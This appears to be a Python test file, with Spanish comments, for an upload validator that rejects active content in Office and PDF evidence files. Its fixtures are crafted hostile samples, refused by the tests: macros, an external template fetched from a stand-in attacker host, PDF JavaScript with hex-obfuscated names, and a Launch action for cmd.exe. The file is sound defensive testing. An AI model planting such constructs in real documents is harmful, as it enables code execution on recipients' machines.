"""Contenido activo en la subida de evidencias (EVD-01 y EVD-02).

Los documentos se construyen en memoria."""

import zipfile
from io import BytesIO

import pytest
from fastapi.testclient import TestClient
from pypdf import PdfWriter
from pypdf.actions import JavaScript

from app.core.contenido_activo import ContenidoNoPermitido, validar_ooxml, validar_pdf
from app.models.user import User

from .test_evidence import _subir

_DOCX = "application/vnd.openxmlformats-officedocument.wordprocessingml.document"
_RELACION_EXTERNA = (
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    '<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{tipo}" '
    'Target="http://atacante.example/x.dotm" TargetMode="External"/></Relationships>'
)


def _ooxml(principal: str = "word/document.xml", extra: dict[str, bytes] | None = None, tipos: str = "<Types/>") -> bytes:
    salida = BytesIO()
    with zipfile.ZipFile(salida, "w", zipfile.ZIP_DEFLATED) as documento:
        documento.writestr("[Content_Types].xml", tipos)
        documento.writestr(principal, "<doc/>")
        for nombre, datos in (extra or {}).items():
            documento.writestr(nombre, datos)
    return salida.getvalue()


def _pdf(*, javascript: bool = False, cifrado: bool = False) -> bytes:
    escritor = PdfWriter()
    escritor.add_blank_page(width=200, height=200)
    if javascript:
        escritor.add_open_action(JavaScript("app.alert(1)"))
    if cifrado:
        escritor.encrypt("clave-de-prueba", algorithm="RC4-128")
    salida = BytesIO()
    escritor.write(salida)
    return salida.getvalue()


def _pdf_a_mano(accion: str) -> bytes:
    cuerpo = f"1 0 obj<</Type/Catalog/Pages 2 0 R/OpenAction {accion}>>endobj\n"
    cuerpo += "2 0 obj<</Type/Pages/Kids[]/Count 0>>endobj\n"
    return b"%PDF-1.4\n" + cuerpo.encode() + b"trailer<</Root 1 0 R>>\n%%EOF"


def test_documentos_legitimos_se_admiten():
    validar_ooxml(_ooxml(), ".docx")
    validar_ooxml(_ooxml("xl/workbook.xml"), ".xlsx")
    validar_pdf(_pdf())


@pytest.mark.parametrize(
    "contenido",
    [
        _ooxml(extra={"word/vbaProject.bin": b"macro"}),
        _ooxml(tipos='<Types><Default ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>'),
        _ooxml(extra={"word/media/foto.png": b"MZ ejecutable disfrazado"}),
        _ooxml(extra={"word/media/instalar.exe": b"x"}),
        _ooxml(extra={"word/embeddings/oleObject1.bin": b"ole"}),
        _ooxml(extra={"word/activeX/activeX1.xml": b"<x/>"}),
        _ooxml(extra={"word/_rels/settings.xml.rels": _RELACION_EXTERNA.format(tipo="attachedTemplate").encode()}),
        _ooxml(extra={"word/_rels/settings.xml.rels": b"<!DOCTYPE a [<!ENTITY b 'c'>]><Relationships/>"}),
        _ooxml("xl/workbook.xml"),
        b"PK\x03\x04 no es un zip de verdad",
    ],
    ids=["macros", "tipo-con-macros", "ejecutable-disfrazado", "ejecutable", "ole", "activex",
         "plantilla-externa", "entidades-xml", "no-es-word", "zip-roto"],
)
def test_documentos_ofimaticos_peligrosos_se_rechazan(contenido: bytes):
    with pytest.raises(ContenidoNoPermitido):
        validar_ooxml(contenido, ".docx")


def test_un_hipervinculo_externo_normal_se_admite():
    enlace = _RELACION_EXTERNA.format(tipo="hyperlink").encode()
    validar_ooxml(_ooxml(extra={"word/_rels/document.xml.rels": enlace}), ".docx")


@pytest.mark.parametrize(
    "contenido",
    [
        _pdf(javascript=True),
        _pdf(cifrado=True),
        _pdf_a_mano("<</S/JavaScript/JS(app.alert\\(1\\))>>"),
        _pdf_a_mano("<</S/J#61vaScript/J#53(x)>>"),
        _pdf_a_mano("<</S/Launch/F(cmd.exe)>>"),
        b"%PDF-1.4\nbasura sin objetos",
    ],
    ids=["javascript", "cifrado", "javascript-a-mano", "nombres-en-hexadecimal", "lanzar-programa", "ilegible"],
)
def test_pdf_con_contenido_activo_o_ilegible_se_rechaza(contenido: bytes):
    with pytest.raises(ContenidoNoPermitido):
        validar_pdf(contenido)


def test_la_api_rechaza_un_docx_con_macros(client: TestClient, admin_org_a: User):
    respuesta = _subir(
        client, admin_org_a, filename="informe.docx", content_type=_DOCX,
        contenido=_ooxml(extra={"word/vbaProject.bin": b"macro"}),
    )
    assert respuesta.status_code == 422
    assert "macros" in respuesta.json()["detail"]["message"]
